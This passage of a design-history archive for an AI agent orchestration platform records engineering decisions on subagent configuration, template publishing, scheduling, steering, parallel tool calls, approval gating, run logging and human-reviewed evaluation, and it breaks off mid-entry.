# Design history (archive)

Why the code is the way it is: every design decision, bug post-mortem and
trade-off that used to live in `CLAUDE.md`, moved here word for word on
2026-11-16 so it is not loaded into every session.

**This file is not read up front. Search it.** See "Design history" in
`CLAUDE.md` for how. Each entry is one `## H-NNN · title` section with a
`Files:` line naming every path it mentions, so `grep -n "<path or name>"`
finds the entries about the code you are touching.

Entries describe the code **as of the date in them**. Code moves; if an
entry names a file or function, check it still exists before relying on it.

## H-001 · A subagent is a configuration, not a graph

Area: pattern  
Files: agents/contracts.py, templates/

**A subagent is a configuration, not a graph.** `SubAgent` (table
`orchestrator_subagent`) replaced `Workflow` as the unit: a prompt, a model, the
capabilities it is granted, and — the two fields that make configuration able to
replace code — `output_schema` (a *named* contract from `agents/contracts.py`,
closed registry, because the UI can only render shapes it has a panel for) and
`fanout`. There is deliberately **no `kind` column and no "orchestrator" kind**:
an agent that delegates is one holding the `subAgents` grant, so composition is
checked by the same mechanism as web search rather than by a second code path.
`Workflow` itself is gone: the model and its CRUD went with the DAG product,
and `templates/` survives only for its migrations.

## H-002 · A template is a starting point, and it travels without ids

Area: pattern  
Files: /templates, agents/gallery/, agents/tests/test_gallery.py, templates/models.py

**A template is a starting point, and it travels without ids.** The gallery
(`agents/gallery/`, `/templates`) is **code, not rows** — `templates/models.py`
already said why: an agent template is a `SubAgent` used as a starting point, so
a table would hold columns that already exist on the thing it installs into, and
a migration-seeded row would drift from the serializer that validates it. Each
entry carries a flat `AgentConfig`, which is what makes the install screen
honest: it renders the same `tools` / `guardrails` keys the serializer stores and
the runtime enforces, because there is only one copy of them, and a template the
builder would refuse fails a test rather than 400-ing the first installer.
Install writes through `AgentSerializer` like every other save — a second write
path is a second place to forget the ownership check, and here that check is the
whole reason a shared agent is safe to install. What a template asks for is a
**requirement**, never an id (`{key, type, label, why, optional}`): a config
naming knowledge base 2 would, installed elsewhere, not break — it would
silently read *someone else's* row 2. The API attaches the caller's own
candidates to each requirement, computed with the same predicate the serializer
validates against (`visible_servers_sync`), because a picker offering what the
validator would refuse is worse than an empty one; a `provider` hint reorders
that pool and never filters it, so a mailbox connection named something
unexpected stays choosable. Credentials never travel. Tests:
`agents/tests/test_gallery.py`.

## H-003 · Publishing writes the requirements the author would not have

Area: pattern  
Files: /a/<slug>, /templates, agents/publishing.py::to_shareable, agents/tests/test_sharing.py, lib/nextPath.ts::safeNext

**Publishing writes the requirements the author would not have.** A curated
template is code; a *published* agent is a `SharedAgent` row (2026-09-04),
because it carries what only exists once published — author, install count,
visibility, version. Both are listed and installed by the same code on
`/templates` (Explore), differing only in `source`. Four things carry it.
`agents/publishing.py::to_shareable` **strips every id and mints a requirement
in its place**, and **fails rather than drops** when one no longer resolves — a
dropped id is an agent arriving in a stranger's account missing the corpus it
was written around, answering from nothing and merely looking stupid. The
projection is an **allow-list** (`SHAREABLE_KEYS`), never `to_config()` minus a
few keys: a denylist publishes every field added to `AgentConfig` later, and
the first one carrying something private is a leak nobody wrote a line of code
to cause. A listing is a **snapshot, not a pointer** — rendering the author's
live agent would let them widen the grants of something already listed without
anyone re-consenting, which is also why `subagent` is `SET_NULL` and why
withdrawing **unlists rather than deletes**. And there are **three
visibilities**, the lesser ones being the point: `link` (by slug, still needs
an account) < `platform` (listed to signed-in users) < `public` (readable with
no account at `/a/<slug>`), defaulting to `platform` and never the widest — so
sharing with one colleague is not the same act as publishing to the open
internet. `public` is the app's **second unauthenticated surface** after the
webhook receiver and inherits its rules: every refusal is the same 404 (else it
enumerates what people published privately), the anonymous projection is a
*separate function* rather than the signed-in one with a flag (`candidates` and
`is_mine` are computed from a caller that does not exist there), and the
listing is capped because DRF pagination never reaches `@api_view` function
views. Installing stays authenticated. A visitor sent to sign in carries
`?next=`, guarded by `lib/nextPath.ts::safeNext`, which refuses anything that
is not a same-origin path — an open redirect on a sign-in screen is a
credential-phishing primitive. Requirement labels default to the source rows' own
names (which is a fact about the author's account), so the publish screen shows
every one editable before anything is written — nothing not on that screen
travels. Tests: `agents/tests/test_sharing.py`.

## H-004 · One door

Area: pattern  
Files: agents/agent/runtime.py::start_agent_run

**One door.** Every run starts at `agents/agent/runtime.py::start_agent_run` /
`run_agent`, with a `caller` of `chat | orchestrator | trigger | api`. Callers
differ in configuration, never in code path — a second way to start a run is a
second place for the guardrail checks to be forgotten, which is how the DAG
product ended up with a supervisor, a task queue and a trigger manager that each
started work slightly differently. `caller in UNATTENDED_CALLERS` requires
`SubAgent.allow_unattended`, which is off on every row until someone turns it on.

## H-005 · Delegation is bounded in three directions, and each compounds

Area: pattern  
Files: agents/agent/orchestrator.py

**Delegation is bounded in three directions, and each compounds.** Depth
(`TurnContext.depth`, `MAX_DELEGATION_DEPTH`, plus workers get a *narrowed*
toolbox so they never inherit `subAgents`); budget (`divide_budget` reserves and
splits the spend cap up front, because `check_guardrails` is read-then-run and N
`gather`ed siblings all see the same "under the cap" answer); and result size
(per-worker cap then a proportional whole-fanout cap — trimming by arrival order
would make the answer depend on which provider replied first). Workers get
throwaway `thread_id`s: the checkpointer, not the `history` list, is what
actually holds a conversation. See `agents/agent/orchestrator.py`.

## H-006 · Triggers are back, invocation-shaped

Area: pattern  
Files: /api/orchestrator/hooks/<secret>/, agents/scheduler.py

**Triggers are back, invocation-shaped.** `Trigger` rows carry `mode`
(`schedule | webhook | event`), an indexed `next_due_at`, and an overlap policy.
The sweep runs in-process via `agents/scheduler.py` under a DB lease
(`SchedulerLease`, started on the first HTTP request) — no crontab, no broker;
beat (`orchestrator.sweep_triggers`) and `manage.py run_due_triggers` remain as
alternatives, and the per-slot claim in `sweep.prepare` makes running several
of them at once safe (the second reports `busy`). Gating lives in
`sweep.prepare` (shared by all three callers); only waiting differs — the beat
path blocks via `start_agent_run_and_wait`, the loop and run-now start
detached. The old
node-shaped machinery is *not* back: no `TriggerState` cursors, no polling.
`/api/orchestrator/hooks/<secret>/` is the one unauthenticated route in the app;
it answers **404 for every refusal** so it cannot be used to probe which secrets
are live, and the inbound body is context, never the goal.

## H-007 · The scheduler loop runs every periodic job, not just triggers (2026-09-26)

Area: pattern  
Files: agents/tests/test_scheduler.py::PeriodicJobTests, notifications/tests/test_scheduled_sweep.py

**The scheduler loop runs every periodic job, not just triggers (2026-09-26).**
`CELERY_BEAT_SCHEDULE` is the one list of periodic jobs, and production runs no
Celery — so there, a beat entry nothing else ran simply never happened. Run
recovery, the recycle-bin purge and checkpoint pruning ran nowhere (runs cut
off by a deploy read "running" for ever; the 30-day purge promise was not
kept), and the two notification sweeps ran from host cron as whole Django
processes *inside* the backend's 384 MB, which stacked and OOM-killed daphne
(the September restarts, and a 502 on sign-in). `agents/scheduler.py::
PERIODIC_JOBS` now runs each on its beat interval, read from the same settings,
under the same lease, each **detached** (`spawn`) so a slow purge never delays
schedules or lets the lease lapse, and **skipped while its last run is still
going**. `NOT_IN_PROCESS` names the two it does not run and why: the trigger
sweep (the loop itself) and the workspace sweep (its own event loop, no
engine). Missions joined the loop on 2026-09-28 — see "A mission is a chain
of detached runs". A test fails if
a beat entry is in neither table. The scheduled-reminder sweep became
**claim-then-send** in the same change (a conditional UPDATE per firing, handed
back if delivery fails), because during a rollout the old cron job and the new
loop sweep in the same minute; `test_two_sweeps_at_once_send_a_reminder_only_once`
pins it. Tests: `agents/tests/test_scheduler.py::PeriodicJobTests`,
`notifications/tests/test_scheduled_sweep.py`.

## H-008 · A restart is ~11 s, not 44 (2026-09-26)

Area: pattern  
Files: /tmp, core/management/commands/boot.py, core/tests/test_boot.py, learning/16_deploy_downtime_and_background_work.md

**A restart is ~11 s, not 44 (2026-09-26).** The image's `CMD` ran
`collectstatic --clear`, `migrate` and `populate_models` as three processes, each
importing Django again, on every start — crash restarts included — and ran
daphne under `sh -c` without `exec`, so `docker stop` waited out the 10 s grace
and killed it. Now static files are collected at **build** time, and one
`manage.py boot` (`core/management/commands/boot.py`) migrates and seeds the
catalogue **once per container** (a `/tmp` marker, so a deploy re-seeds and a
crash restart does not; `--force-seed` after restoring a database), then
`exec daphne`. Measured in the built image at 384 MB: stop 1.3 s (clean exit),
restart-to-listening 11.4 s; a production deploy (2026-09-26b) was ~20 s of API
downtime, down from ~55, on the box's slower CPU. Why each second matters and what a restart does to
streams, runs, the lease and cron: `learning/16_deploy_downtime_and_background_work.md`.
Tests: `core/tests/test_boot.py`.

## H-009 · A schedule is read in its own timezone and stored in UTC (2026-08-29)

Area: pattern  
Files: /, agents/triggers.py

**A schedule is read in its own timezone and stored in UTC (2026-08-29).** The
cron walker took no zone, so `0 9 * * *` fired at 09:00 UTC — 14:30 for the
owner — and `agents/triggers.py` said per-user zones were a separate feature.
They are now `Trigger.timezone`: `next_run_after(cron, after, tz)` walks local
wall-clock minutes and converts back, so the indexed column still means one
thing on every row while "every day at 9" means nine in the morning where the
user is. The two DST cases are decided rather than left to chance — the
spring-forward gap **skips** (inventing an instant for an 02:30 that does not
exist fires at an hour nobody asked for) and the autumn fold fires **once**, the
second occurrence filtered by the strictly-increasing check callers already
depend on. Four more things landed with it, each closing a way a schedule could
fail silently. **`overlap='queue'` now exists**: it was a choice the UI offered
and the sweep never implemented, so a queued firing fell straight through and
ran immediately — `queued_for` is where "later" is written down, with a 6h TTL
because a 09:00 report delivered at midnight is not the report anyone asked for.
**`starts_at`/`ends_at`**, so a schedule outside its window is *not live* rather
than broken. **`last_outcome`/`last_error`**, because the reason a firing was
refused existed only in a server log the owner cannot read, while they watched
it fail five times and disable itself. And **an impossible cron is disabled with
a reason** instead of parking `next_due_at` at NULL, which looks exactly like a
working row in every listing. `describe()` renders an expression in words —
`0 9 * * 1` and `9 0 * * 1` are both valid, both plausible, and nine hours
apart, and that is the one mistake nothing downstream can catch.

## H-010 · The reading is written twice, and the two copies must agree word for word

Area: pattern  
Files: agents/tests/test_schedules.py, agents/tests/test_schedules.py::DescribeTests.CANONICAL, lib/cron.ts::describe, src/lib/__tests__/cron.test.ts

**The reading is written twice, and the two copies must agree word for word.**
`lib/cron.ts::describe` renders while the user types; `agents/triggers.py::
describe` replaces it ~350ms later when the preview lands. A wording that
differs by one word therefore shows up as the sentence rewriting itself under
the cursor, which reads as a bug even when both readings are correct — so the
expected strings are pinned as the *same table* in
`agents/tests/test_schedules.py::DescribeTests.CANONICAL` and
`src/lib/__tests__/cron.test.ts`. Two rules the wording follows, both learned
from readings that were true and useless: it never enumerates more than six
clock times (`0,30 9-17 * * 1-5` read as "at **18 times a day**", which is not
a sentence, and `0 */4 * * *` answered with six timestamps when the user had
picked "every 4 hours"), and an interval phrase never takes a day clause, so
`* * * * *` is "Every minute" rather than "Every minute, every day".
`POST /api/orchestrator/triggers/preview/` answers **200 with `valid: false`**
for a bad expression, because the caller is a field being typed in. Tests:
`agents/tests/test_schedules.py`, `src/lib/__tests__/cron.test.ts`.

## H-011 · One cron field cannot own a list of schedules

Area: pattern  
Files: —

**One cron field cannot own a list of schedules.** An agent may now have several
(a weekday briefing and a Friday wrap-up are two schedules, not one unreadable
expression), so `Trigger.origin` says which row the agent builder's single field
round-trips. `sync_schedule` reconciles `origin='builder'` only — the builder
PATCHes constantly, and an unscoped reconcile means every save from that screen
deletes a schedule added on the Schedules page. Migration `0020` marks every
pre-existing schedule `builder`, which is what they were: until it landed,
`sync_schedule` was the only thing that ever created one. That backfill is what
lets the runtime have a rule instead of a read-time guess — "adopt it if it is
the only one" cannot tell a legacy row from a deliberately manual one, and
quietly overwrites the second. The Schedules page is where schedules are now
made and edited; it could previously only list and delete them.

## H-012 · Steering needs no `interrupt()`

Area: pattern  
Files: chat/turn/agent.py::steering_node, chat/turn/steering.py

**Steering needs no `interrupt()`.** `interrupt()` exists to stop and wait for an
actor outside the graph; a steer is already in the mailbox by the time the graph
looks. So it is a plain node (`chat/turn/agent.py::steering_node`) that drains
`chat/turn/steering.py` and returns a `HumanMessage` — which `_split_transcript`
then peels off as the trailing prompt, exactly where a new instruction belongs.
It sits on `tools -> steering -> agent`, the only boundary where a new user
message cannot separate an assistant turn from the `tool` messages answering its
call ids. In-process like `ChatRun`.

## H-013 · The mailbox is a queue, not a slot (2026-09-04)

Area: pattern  
Files: chat/tests/test_steering.py

**The mailbox is a queue, not a slot (2026-09-04).** It was single-slot,
last-write-wins, on the reasoning that two steers between boundaries mean the
user changed their mind. True of a correction, false of the normal case: people
steer *additively* — "also check pricing", then "and the changelog" — and three
instructions silently became one while the API reported success for all three.
`take()` now drains the whole FIFO and joins it into **one** `HumanMessage`,
which is not a detail: `_split_transcript` peels a single trailing human message
off as the turn's prompt, so returning three would leave two sitting unread in
the transcript and still billed. Bounded in two places because a steer is
re-billed on every later turn of the run — `MAX_STEER_CHARS` per message,
`MAX_BATCH_CHARS` per delivery — and an overfull queue drops the **oldest**
(the user is waiting on the newest) while counting the loss, because an
instruction someone believes was accepted and that vanished is the failure this
module exists to prevent. `autonomy` stays un-drained: a steer is an
instruction to act on once, a mode is a standing answer. Tests:
`chat/tests/test_steering.py`.

## H-014 · A steer the run never read goes back to the user (2026-09-17)

Area: pattern  
Files: chat/tests/test_undelivered_steers.py

**A steer the run never read goes back to the user (2026-09-17).** Steers are
only read on the tools → agent edge, so one sent while the model writes its
final answer has no boundary left. Chat never cleared the mailbox, so it sat
there and was delivered mid-way through the session's *next* turn, after the
API had reported it accepted and the client had reset its counter to zero.
`runs.finish` now drains what is left (`steering.drain_messages`, which keeps
`autonomy`) and appends a `steers_returned` frame after `done`; the client puts
the text back in the input. The status flips before the drain and nothing
awaits in between, so a later steer gets the endpoint's 404 instead of racing
in. `runs.start` also drops anything stale. Tests:
`chat/tests/test_undelivered_steers.py`.

## H-015 · A long run needs a plan, and the plan cannot live in the transcript

Area: pattern  
Files: chat/tests/test_todos.py, chat/turn/todos.py

**A long run needs a plan, and the plan cannot live in the transcript.**
`curate_node` folds the oldest part of the transcript into a summary note, and
the oldest part is where the original instruction is — so by iteration 30 an
agent is working from a compressed trace of its own footprints with no
statement of intent anywhere. `chat/turn/todos.py` is the fix, and the design
turns on one structural fact: **curation only ever rewrites `messages`**, so a
plan parked in `metadata` (which `tools_node` returns and the checkpointer
keeps) is immune by construction rather than by anyone maintaining a list of
exclusions. Four rules carry it. The list holds **intent, never results** —
items carrying output would be a second, worse transcript, also billed every
turn. `update_todos` **replaces the whole list**; add/complete/remove need
stable ids the model must track across turns and will eventually address
wrongly, silently, while replacement is idempotent. It is **re-read, not just
written** — open items ride in the trailing context message every turn, because
a list nothing feeds back is theatre — and it must **never go in the system
prompt**, which is the clock trap exactly: it changes most turns and the system
prompt is the session's cached prefix. `blocked` is a real status so a run can
end honestly; without it, a model told not to stop with open work marks things
done to escape the loop. `update_todos` is in `ALWAYS_AVAILABLE`, not behind a
grant — an agent that may not track what it is doing is not safer, just more
forgetful. Tests: `chat/tests/test_todos.py`.

## H-016 · The graph's step budget is counted in nodes, not in iterations (2026-09-17)

Area: pattern  
Files: chat/tests/test_iteration_limit.py

**The graph's step budget is counted in nodes, not in iterations (2026-09-17).**
`run_turn` sized LangGraph's `recursion_limit` as `max_iterations * 2 + 10`,
written when the loop was `agent -> tools`. It is now four node visits per
iteration (`agent -> tools -> curate -> steering`), so a run died with
`GraphRecursionError` at roughly *half* its configured iterations — and died is
the word: the limit fires before `at_limit` can withhold tools and force a final
answer, so a 40-iteration agent lost the whole run instead of ending with a
partial one. `STEPS_PER_ITERATION` is the constant, and
`chat/tests/test_iteration_limit.py` pins it against `_build_graph`'s node set
so adding a node to the loop cannot silently shorten every run again. Alongside
it, a model that issues tool calls on the last permitted iteration — where tools
were withheld — has them **dropped** rather than dispatched, because dispatching
is what walked past the cap into the recursion limit. Found by the work-tier
benchmark on a month-end close, not by any unit test.

## H-017 · Tool calls in one turn are independent, so the safe ones overlap

Area: pattern  
Files: chat/tests/test_parallel_tools.py

**Tool calls in one turn are independent, so the safe ones overlap.** A model
issues every call in a turn *before* it has seen any result, so no call in a
batch can depend on another — the DAG runs between turns, not inside one. The
runtime still dispatched them one at a time, making three web searches cost
three round trips. `tools_node` now runs in four passes: settle approvals, plan
every call in call order, dispatch (`asyncio.gather` for the safe ones, one at a
time for the rest), then observe and record in call order — one function per
pass (`_settle_gates`, `_plan_calls`, `_dispatch_calls`, `_record_results`,
sharing one `_Batch`; split from a 442-line `tools_node` 2026-09-26). Parallelism is
declared per tool (`@tool(..., parallel=True)`) as an **allow-list**, because
the unsafe cases are unsafe for reasons no name reveals: `execute_python`
captures output by swapping the process-global `sys.stdout`, and an MCP tool's
name is minted at runtime so it can never carry the flag — unknown means serial.
Sensitive tools are excluded whatever they declare. Recording stays in call
order deliberately: `_apply_side_effects` does a read-modify-write on the shared
`meta`, and the observer writes one `AgentStep` per call, so completion order
would reshuffle the transcript and the run's own record between runs of the same
turn. Each call also gets its own context copy — `call_id` was written onto one
shared dict, which is exactly the field a concurrent sibling would clobber, and
`invoke_subagent` reads it to record which call spawned a worker. Tests:
`chat/tests/test_parallel_tools.py`.

## H-018 · ...and the model had never been told to batch them (2026-09-13)

Area: pattern  
Files: agents/agent/runtime.py::build_system_prompt

**...and the model had never been told to batch them (2026-09-13).** The engine
above only helps *within one batch*: a model that calls one tool, waits, then
calls the next gets none of it. Nothing in either prompt asked for that, and
chat's rule 3 (TOOL ECONOMY) pushed the other way — it discourages tool use and
said nothing about issuing several at once. So the parallel path was built and
then fed one item at a time. The guidance now lives in **both** prompts, and the
second is the one that matters: `agents/agent/runtime.py::build_system_prompt`
builds a completely separate prompt that has never included `CORE_RULES`, so a
chat-only edit would have reached everything except the case it was written for
— a chat turn takes a handful of iterations, an agent run may take forty, and
total time is `iterations × (think + write + tools)`, so batching removes whole
round trips rather than shaving one. It is stated to the model as fact because
it is one: `test_read_only_calls_overlap` pins it. Added to chat by *extending
rule 3* rather than appending a rule 14 — `MEMORY_ON_RULE` is already 14, and
the correction belongs where the miscue is.

## H-019 · A turn is measured from before the graph, not from inside it (2026-09-13)

Area: pattern  
Files: /Chat/, chat/tests/test_pipeline.py::PreModelLatencyInstrumentTests, chat/turn/agent.py::_log_latency, docs/ORCHESTRATOR_LATENCY_OPTIMIZATION_PLAN.md

**A turn is measured from before the graph, not from inside it (2026-09-13).**
`chat/turn/agent.py::_log_latency` starts inside `agent_node`, so everything
`run_chat_turn` does first — preflight, the user-message write, history, user
memory, attachments, the vision witness, the `/Chat/` folder write, recall and
intent seeding — was invisible to the only latency instrument the project had.
That is 15-20 sequential awaits on the path to the first token, each a
`sync_to_async` hop onto a locked SQLite, and every "current state" number in
`docs/ORCHESTRATOR_LATENCY_OPTIMIZATION_PLAN.md` was an estimate because of it.
`pipeline._PhaseTimer` emits one `[Latency] pre-model` line per turn, non-zero
phases only — the same contract `_log_latency` keeps, and for the same reason:
it runs on every turn, so it has to be cheap to emit and cheap to grep. It
earned its place on its first run by showing `vision_witness` as the whole of
the segment. Note what it makes visible about **intent seeding**:
`_seed_intent_tool` runs a full `web_search` (or `deep_research`) *before* the
first model call, and `classify_intent` routed a large share of ordinary
questions — "what is", "how to", "explain", "compare", "tell me about" — into
it, while the frontend sends no explicit intent unless the user picks a
non-default mode. (Closed 2026-10-01: an opener is no longer an intent — see
the next paragraph.) Tests:
`chat/tests/test_pipeline.py::PreModelLatencyInstrumentTests`.

## H-020 · A turn runs at a pace, and the model is told its budget (2026-10-01)

Area: pattern  
Files: /, chat/tests/test_pace.py, chat/turn/pace.py

**A turn runs at a pace, and the model is told its budget (2026-10-01).** A
lookup and a month-end close got the same loop: one iteration cap chosen by
intent (and `search` had the *larger* one), a budget the model only met when
tools were withheld on its last pass, and an opener heuristic that predicted
topic rather than size — "explain recursion" paid for a seeded web search while
"audit my Q3 invoices" got nothing. `chat/turn/pace.py` gives every chat turn
one of three paces (`quick` 3 model calls, `standard` 12, `deep` 36;
`thresholds.PACE_ITERATIONS`). Four things carry it. **Nothing classifies the
message up front**: a judge model adds its latency to every turn and hurts the
quick ones most, while the model's first reply already says what the task is.
So the pipeline picks only a *starting* pace from what is certain
(`starting_tier`: a mode the user picked, a command that starts work, an
attachment, a short lookup-shaped question) and **the model promotes itself** —
a batch containing `update_todos`, a delegation or `deep_research`
(`PROMOTING_TOOLS`, pinned to the registry by a test) moves the turn to `deep`
in `tools_node`. Promotion is one-way: a quick turn wrongly promoted costs one
fast round, and a deep turn cannot be made fast afterwards. **The pace lives in
`metadata['pace']`**, not on the frozen `TurnContext` (rebuilt on a resume) and
not in the transcript (curation rewrites it) — the reason the plan is parked
there. `agent_node` reads it every pass for the cap; `TurnContext.
max_iterations` stays the hard ceiling that sizes the recursion limit, which is
why chat now passes the `deep` cap for every turn. **The budget is said out
loud** (`pace.render`): a trailing `system` message each pass with the rounds
left and, for `quick`/`standard`, how to get more (plan first); one round
before the end it says the next reply must be the answer. Trailing, never the
system prompt — it changes every pass (the clock trap). And **`classify_intent`
infers nothing**: only an explicit Search/Research is seeded. A caller with no
`metadata['pace']` (agent runs, evals) gets no tiers and keeps `max_iterations`
as its cap. Since 2026-11-02 it is still told its budget on every pass,
because the longest runs need it most: `pace.render_run` adds a trailing line
with the model call it is on and the tool rounds left (plan first on pass one,
wrap up in the last quarter), and omits it below `RUN_BUDGET_MIN_LIMIT`, where
a run has no rounds to plan across. Not done, deliberately:
reasoning effort is left as the user set it, and a per-agent pace on
`SubAgent` is not built. `[Latency] turn total=… pace=quick>deep tool_calls=…`
is the line to grep; the eval grader `max_tool_calls` joins `max_duration_ms`.
Tests: `chat/tests/test_pace.py`.

## H-021 · Approval is settled before anything is dispatched

Area: pattern  
Files: —

**Approval is settled before anything is dispatched.** `interrupt()` discards a
node's writes and re-runs it from the top, so `tools_node` checking permission
inline would dispatch the safe half of a batch, pause on the sensitive one, and
dispatch the safe half *again* on resume — graph state rolls back, the outside
world does not. Two passes: settle every gate, then run. Rejection is the mirror
of approval (`reject_tool_call`, `POST .../reject/`); before it existed a
declined call left the run paused for ever. Note that LangGraph 1.x **returns**
`__interrupt__` rather than raising, which is what `run_turn` reads — matching
`"Permission required"` against an exception message silently stopped working at
the 1.0 upgrade.

## H-022 · The turn is the unit an agent is recorded in

Area: pattern  
Files: Backend/docs/AGENT_OBSERVABILITY.md, logs/models.py, logs/tests/test_turns.py

**The turn is the unit an agent is recorded in.** A run is a loop of turns, not a pipeline of steps: each turn the model reasons, issues zero or more calls *together*, gets every result back into the same model, and reasons again. So `AgentTurn` is a row (`logs/models.py`), written by `TurnContext.on_model_turn` — a hook mirroring `on_tool_result`, which chat passes `None` for and is unaffected by. It gets `completion.thinking`, never the accumulated `thinking` state, or each turn's reasoning would be a superset of the last and turn 1's thoughts would be attributed to turn 7. Before this the grouping lived in a `config={'iteration','thought'}` blob reassembled at read time by the canvas projection, and the reasoning was `thinking[-150:]` — the same 150 characters copied onto every call in the turn, with the full text discarded when the run closed. A grouping that must be inferred cannot be queried, and 150 characters is not evidence. `AgentStep` (was `NodeExecutionLog`) hangs off its turn, and is **opened before its tool runs**, because `invoke_subagent` starts worker runs *during* dispatch and each records the step that asked for it. Design: `Backend/docs/AGENT_OBSERVABILITY.md`. Tests: `logs/tests/test_turns.py`.

## H-023 · Delegation points at a step, not at a run

Area: pattern  
Files: logs/tests/test_delegation.py

**Delegation points at a step, not at a run.** `ExecutionLog.parent_step` names the tool call that asked for a run, so one FK answers both halves of "who wanted this?": `parent_step.execution` is the orchestrating run and `parent_step.turn.reasoning` is what it was thinking when it delegated. A run-to-run link gives the first and loses the second — which is what the retired `parent_execution` column was, DAG-subworkflow-shaped and never set by anything. `delegation_task` is stored because a worker's goal is generated by the parent model and exists nowhere else. `caller` (`api|chat|orchestrator|trigger`) is separate from `trigger_type`: the latter says *how* a run was invoked, the former *what* invoked it, and both a chat delegation and a direct API call arrive as `trigger_type='api'`. Tests: `logs/tests/test_delegation.py`.

## H-024 · A run is pinned to the configuration that produced it

Area: pattern  
Files: logs/revisions.py::record, logs/tests/test_revisions.py

**A run is pinned to the configuration that produced it.** `SubAgentRevision` snapshots `AgentSerializer.to_config(agent)` — the same flat dict the builder speaks, so a revision is renderable with no second mapping to drift — and `ExecutionLog.revision` is set at run *open* time, because an agent edited mid-run must not retroactively change what its running executions claim to have used. `logs/revisions.py::record` returns None when the diff is empty: the builder PATCHes constantly, and forty identical timeline entries is not a record of decisions. An agent predating revisions gets one minted lazily on its next run rather than by a data migration, so the snapshot goes through the same code path as every other. Tests: `logs/tests/test_revisions.py`.

## H-025 · There is no supervisor any more

Area: pattern  
Files: agents/agent/runtime.py, agents/views/hitl.py, auth/profile/, chat/tools/, executor/engine.py, executor/king.py, orchestrator/settings/update/

**There is no supervisor any more.** `KingOrchestrator` (`executor/king.py`, 1570 lines) ran the DAG lifecycle; the emptied `executor` app itself was deleted 2026-09-19: it invoked the compiled LangGraph graph through `executor/engine.py`, generated LLM "thoughts", and paused runs for HITL. It was retired with the workflow product. Its last two callers were already inert — `respond_to_hitl` pushed onto an in-memory queue that only a running DAG could populate, and `update_settings` wrapped a three-field `UserProfile` write in a per-process singleton. `respond_to_hitl` now does the real work directly (`agents/views/hitl.py`); the settings view and its `orchestrator/settings/update/` route were deleted 2026-09-18, because the credential id it wrote was read by no model call — account defaults go through `auth/profile/`. Agent runs never went through King: `agents/agent/runtime.py` dispatches tools via `GRANT_TOOLS` into `chat/tools/`.

## H-026 · The agent canvas is retired (2026-08-24)

Area: pattern  
Files: /agents, /agents/:id/canvas, /api/logs/, /runs, agents/views/canvas.py, agents/{id}/graph/, agents/{id}/runs/, components/workflow/, executions/{eid}/graph/, graph_projection.py, lib/executionEvents.ts, pages/AgentCanvas.tsx, test_agent_canvas.py

**The agent canvas is retired (2026-08-24).** `/agents/:id/canvas` projected a
run onto a ReactFlow graph: `graph_projection.py` turned an agent into a
capability map and a run into a node graph, behind three endpoints
(`agents/{id}/graph/`, `agents/{id}/runs/`, `executions/{eid}/graph/`). All of
it is gone — the projection, `agents/views/canvas.py`, `test_agent_canvas.py`,
`pages/AgentCanvas.tsx`, the whole `components/workflow/` directory,
`lib/executionEvents.ts`, and the `reactflow` dependency, which had no other
consumer. The route redirects to `/agents`. **What did not change is how a run
is recorded**: `ExecutionLog` → `AgentTurn` → `AgentStep` is written exactly as
before, and is read on `/runs`, in the Inbox, and through `/api/logs/`. Only the
graph *view* went; a graph was never the storage.

## H-027 · LLM-driven workflow authoring is gone with the canvas

Area: pattern  
Files: executor/generation.py, executor/llm_json.py

**LLM-driven workflow authoring is gone with the canvas.** `executor/generation.py` turned a prompt into a node graph for the DAG editor; there is no editor and no graph runtime to receive one. If agent plans become LLM-authored, that is a new thing built against the agent model, not a revival of this — `executor/llm_json.py`'s reply parser went with it.

## H-028 · An eval score is provisional until a person has been asked

Area: pattern  
Files: Backend/docs/EVALUATION.md, eval/, eval/tests/, graders.py

**An eval score is provisional until a person has been asked.** `eval/` grades an agent's answers with a registry of small assertions (`graders.py`), but the number that matters is `EvalRun.grader_agreement` — how often a human reviewer agreed with those assertions. That is why a verdict **overrides without overwriting**: `EvalResult.auto_passed` keeps the graders' answer for ever and `EvalReview.verdict` is what the score is computed from, because agreement cannot be computed from a column that was overwritten. Three consequences follow. A run with anything queued sits in `awaiting_review` with `passed = NULL`, so a score that can still move is never reported as final. A case with no graders returns `auto_passed = None` and is queued under every policy but `none` — vacuous truth is how an empty suite reports 100%. And the default policy is `disagreement`, which queues exactly the results where the judge and the exact checks disagree, or the judge was uncertain (2026-09-19; deterministic splits are partial failures, not uncertainty): the only policy whose review cost does not grow with the suite. Sweeps abort on a *guardrail* refusal but carry on past a per-case failure, since two hundred rows all reading "spend cap reached" is not a report. Errored and skipped results never enter review; a legacy pending row is visible as **Dismiss** (`unsure`), which removes the result, its eval-only trace and hidden attempt files rather than recording a verdict on a non-answer. Finished sweeps or suites can be deleted from Evals, which cleans their history, eval traces, hidden attempt files and suite worlds; active/cancelling sweeps refuse deletion. Design: `Backend/docs/EVALUATION.md`. Tests: `eval/tests/`.

## H-029 · Evaluation is production-grade (2026-09-19)

Area: pattern  
Files: /evals, /runs, Backend/docs/EVALUATION_PRODUCTION_PLAN.md, DEPLOYMENT.md, eval/recovery.py

**Evaluation is production-grade (2026-09-19).** The plan in `Backend/docs/EVALUATION_PRODUCTION_PLAN.md` landed in full: eval runs use their own `caller='eval'` (excluded from spend caps, stats, `/runs` and insights; cost kept as `by_caller['eval']`), sweeps recover after a restart (`eval/recovery.py`, 3 h), judge cost is recorded per grade and on the scorecard, baselines are accepted per suite+model (`benchmark accept`, vs-baseline column), the judge is calibrated (`JudgeCalibration`, `benchmark calibrate`, `/evals` Judge card), the smoke tier gates deploys (`benchmark run --tier smoke --gate`, `DEPLOYMENT.md` step), quality is captured (`Feedback`, `RunSignal`, `failure_category`, `/evals` Quality tab, thumbs on chat + runs), a bad run becomes a case (`POST /api/eval/cases/from-run/`, "Save as eval case"), and external sets arrive through adapters (`ifeval`, `gaia`, `dabench`, `simpleqa`) with the bare-model control (`--bare`, agent-vs-bare deltas). Plan: `Backend/docs/EVALUATION_PRODUCTION_PLAN.md` (status: implemented 2026-09-19; paid runs — baseline, calibration, gate proof — still need the user's go-ahead).

## H-030 · An eval never stops to ask; it records what it would have asked

Area: pattern  
Files: /evals, EVAL_ENVIRONMENTS_PLAN.md, chat/tools/agents.py::worker_caller, chat/tools/ask.py, eval/generator.py, eval/tests/test_delegated_eval_workers.py, eval/tests/test_eval_mode.py

**An eval never stops to ask; it records what it would have asked
(2026-09-24).** An eval ran at the agent's own autonomy, so an `ask` agent
paused at its first gated call — a real `HITLRequest` in the owner's Inbox, the
reminder ladder started for a test, the case ended as an error — and "did it
ask a question" was a keyword scan of the answer. Now `caller='eval'` sets
`TurnContext.record_intents`: the gate is still *decided* under the agent's
